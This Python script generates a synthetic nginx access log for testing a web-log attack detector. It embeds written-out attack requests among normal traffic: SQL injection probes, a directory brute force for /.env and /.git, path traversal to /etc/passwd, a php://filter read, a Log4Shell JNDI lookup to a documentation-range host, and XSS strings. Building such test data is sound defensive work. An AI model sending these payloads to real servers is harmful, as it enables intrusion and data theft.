"""
Builds sample_logs/access.log, a fake nginx log with normal traffic and four
attackers mixed in, so you can see weblogwatch work without a real server.

All IPs come from the ranges set aside for documentation (192.0.2.x,
198.51.100.x, 203.0.113.x), so none of them belong to anyone real.

The random seed is fixed, so the log comes out the same every time and the
tests can rely on it.

Usage:
    python generate_sample_log.py
"""

from __future__ import annotations

import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUT = Path(__file__).parent / "sample_logs" / "access.log"

BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
NORMAL_PAGES = ["/", "/about", "/blog", "/blog/first-post", "/contact", "/static/app.js",
                "/static/style.css", "/favicon.ico", "/products?id=4", "/search?q=red+shoes"]
NORMAL_IPS = ["192.0.2.10", "192.0.2.11", "198.51.100.5", "198.51.100.6", "203.0.113.20"]


def line(ip, when, method, path, status, size, ua, referer="-"):
    stamp = when.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "{referer}" "{ua}"\n'


def main() -> None:
    rng = random.Random(1337)
    t = datetime(2026, 12, 15, 9, 0, 0, tzinfo=timezone.utc)
    out = []

    def tick(seconds=None):
        nonlocal t
        t += timedelta(seconds=seconds if seconds is not None else rng.randint(1, 20))
        return t

    # Normal visitors, spread over the morning.
    for _ in range(150):
        out.append(line(rng.choice(NORMAL_IPS), tick(), "GET", rng.choice(NORMAL_PAGES),
                        200, rng.randint(300, 9000), BROWSER))

    # Attacker 1: sqlmap against the product page. One request gets a 200,
    # which is exactly the kind of line that should float to the top.
    sqlmap = "sqlmap/1.8.11#stable (https://sqlmap.org)"
    for p in ["/products?id=4'", "/products?id=4' AND '1'='1",
              "/products?id=4 AND SLEEP(5)", "/products?id=4' --",
              "/products?id=-1 UNION ALL SELECT NULL,table_name FROM information_schema.tables"]:
        status = 200 if "UNION" in p else 500
        out.append(line("203.0.113.66", tick(1), "GET", p.replace(" ", "%20"), status, 1200, sqlmap))

    # Attacker 2: a directory brute force with gobuster, lots of 404s.
    words = ["admin", "backup", "old", "test", "dev", "api", "v1", "v2", "login", "panel", "db", "tmp",
             "uploads", "private", "secret", "staging", "debug", "console", "server-status", "cgi-bin",
             "shell", "config", "install", "setup"]
    for w in words:
        out.append(line("198.51.100.23", tick(0), "GET", "/" + w, 404, 162, "gobuster/3.6"))
    out.append(line("198.51.100.23", tick(0), "GET", "/.env", 404, 162, "gobuster/3.6"))
    out.append(line("198.51.100.23", tick(0), "GET", "/.git/HEAD", 404, 162, "gobuster/3.6"))

    # Attacker 3: path traversal (double encoded) and a Log4Shell attempt,
    # with a browser user agent so the UA rule alone wouldn't catch them.
    out.append(line("192.0.2.44", tick(), "GET", "/download?file=..%252f..%252f..%252fetc%252fpasswd", 403, 150, BROWSER))
    out.append(line("192.0.2.44", tick(), "GET", "/page?view=php://filter/convert.base64-encode/resource=index", 200, 3100, BROWSER))
    out.append(line("192.0.2.44", tick(), "GET", "/", 200, 5000, "${jndi:ldap://203.0.113.99/a}"))

    # Attacker 4: someone testing the search box for XSS.
    out.append(line("203.0.113.9", tick(), "GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", 200, 900, BROWSER))
    out.append(line("203.0.113.9", tick(), "GET", "/search?q=%3Cimg%20src=x%20onerror=alert(1)%3E", 200, 900, BROWSER))

    # A couple of junk lines, because real logs always have some.
    out.append("this is not a log line\n")
    out.append('192.0.2.10 - - [garbage] "\\x16\\x03\\x01" 400\n')

    # More normal traffic after the attacks.
    for _ in range(50):
        out.append(line(rng.choice(NORMAL_IPS), tick(), "GET", rng.choice(NORMAL_PAGES),
                        200, rng.randint(300, 9000), BROWSER))

    OUT.parent.mkdir(exist_ok=True)
    OUT.write_text("".join(out), encoding="utf-8")
    print(f"Wrote {len(out)} lines -> {OUT}")


if __name__ == "__main__":
    main()
